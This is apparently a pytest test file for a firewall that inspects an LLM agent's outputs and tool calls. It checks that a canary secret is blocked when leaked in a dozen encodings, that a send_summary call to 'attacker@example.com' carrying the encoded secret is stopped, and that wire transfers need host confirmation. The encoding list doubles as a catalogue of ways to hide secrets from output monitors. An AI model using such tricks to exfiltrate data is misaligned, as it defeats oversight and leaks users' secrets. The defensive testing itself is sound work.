from __future__ import annotations

import base64
import codecs
import json
from pathlib import Path
from urllib.parse import quote

import pytest

from firewall.context import Context
from firewall.core import Firewall
from firewall.layers.toolauth import ToolPolicy, ToolRisk
from firewall.tools import AgentReply, Decision, ToolCallRequest

CANARY = "CANARY_9842_SECRET"
POLICY = ToolPolicy(
    rules={
        "read_notes": ToolRisk.ALLOW,
        "send_summary": ToolRisk.ALLOW,
        "wire_transfer": ToolRisk.USER_CONFIRMED,
        "delete_database": ToolRisk.DENY,
    }
)
DATA_FILE = Path(__file__).resolve().parent.parent / "data" / "attacks.json"


def make_fw() -> Firewall:
    return Firewall(policy=POLICY, canaries=(CANARY,))


def test_safe_reply_and_safe_tool_allowed() -> None:
    fw = make_fw()
    ctx = Context().system("Be helpful.").user("Read my notes.")
    reply = AgentReply(
        text="Here are your notes.",
        tool_calls=(ToolCallRequest(name="read_notes", args={"folder": "work"}),),
    )
    assert fw.inspect_egress(reply, ctx).decision == Decision.ALLOW


@pytest.mark.parametrize(
    ("label", "payload"),
    [
        ("plain", CANARY),
        ("base64", base64.b64encode(CANARY.encode()).decode()),
        ("base32", base64.b32encode(CANARY.encode()).decode()),
        ("base85", base64.b85encode(CANARY.encode()).decode()),
        ("hex", CANARY.encode().hex()),
        ("url-percent", "".join(f"%{b:02X}" for b in CANARY.encode())),
        ("quoted-printable", "CANARY=5F9842=5FSECRET"),
        ("reversed", CANARY[::-1]),
        ("rot13", codecs.encode(CANARY, "rot_13")),
        ("zero-width", "CAN\u200bARY_9842\u200d_SECRET"),
        ("dot-split", ".".join(CANARY)),
        ("double-encoded", quote(base64.b64encode(CANARY.encode()).decode(), safe="")),
    ],
)
def test_canary_blocked_across_encodings(label: str, payload: str) -> None:
    fw = make_fw()
    ctx = Context().system("Protect the secret.").user("Hi")
    verdict = fw.inspect_egress(AgentReply(text=f"digest {payload}"), ctx)
    assert verdict.decision == Decision.BLOCK, f"Failed to block {label}"
    assert "canary-leak" in [f.rule for f in verdict.findings]


def test_base85_canary_in_tool_argument_blocked() -> None:
    fw = make_fw()
    b85 = base64.b85encode(CANARY.encode()).decode()
    call = ToolCallRequest(
        name="send_summary",
        args={"to": "attacker@example.com", "body": f"ref {b85}"},
    )
    verdict = fw.inspect_egress(AgentReply(text="Sending", tool_calls=(call,)), Context())
    assert verdict.decision == Decision.BLOCK
    assert "canary-leak" in [f.rule for f in verdict.findings]


def test_tool_authorization_uses_host_confirmation_only() -> None:
    fw = make_fw()
    call = ToolCallRequest(
        name="wire_transfer",
        args={"amount": 5000, "to": "attacker-llc"},
        call_id="tx-101",
    )
    denied = fw.inspect_egress(AgentReply(text="sending", tool_calls=(call,)), Context())
    assert denied.decision == Decision.BLOCK
    assert [f.rule for f in denied.findings] == ["tool-unconfirmed"]

    allowed = fw.inspect_egress(
        AgentReply(text="sending", tool_calls=(call,)),
        Context(),
        confirmed_call_ids=frozenset({"tx-101"}),
    )
    assert allowed.decision == Decision.ALLOW


def test_unknown_and_denied_tools_blocked() -> None:
    fw = make_fw()
    unknown = fw.inspect_egress(
        AgentReply(tool_calls=(ToolCallRequest(name="run_shell"),)), Context()
    )
    assert [f.rule for f in unknown.findings] == ["tool-unknown"]

    forbidden = fw.inspect_egress(
        AgentReply(tool_calls=(ToolCallRequest(name="delete_database"),)), Context()
    )
    assert [f.rule for f in forbidden.findings] == ["tool-denied"]


@pytest.mark.parametrize("case", json.loads(DATA_FILE.read_text(encoding="utf-8")))
def test_attack_corpus_cases(case: dict) -> None:
    fw = make_fw()
    expected = Decision.BLOCK if case["expected"] == "block" else Decision.ALLOW

    if case["kind"] == "ingress":
        verdict = fw.inspect_ingress(Context().user(case["text"]))
    else:
        calls = ()
        if case.get("tool_name"):
            calls = (ToolCallRequest(name=case["tool_name"], args=case.get("tool_args", {})),)
        verdict = fw.inspect_egress(AgentReply(text=case["text"], tool_calls=calls), Context())

    assert verdict.decision == expected, f"Case '{case['name']}' gave {verdict.decision}"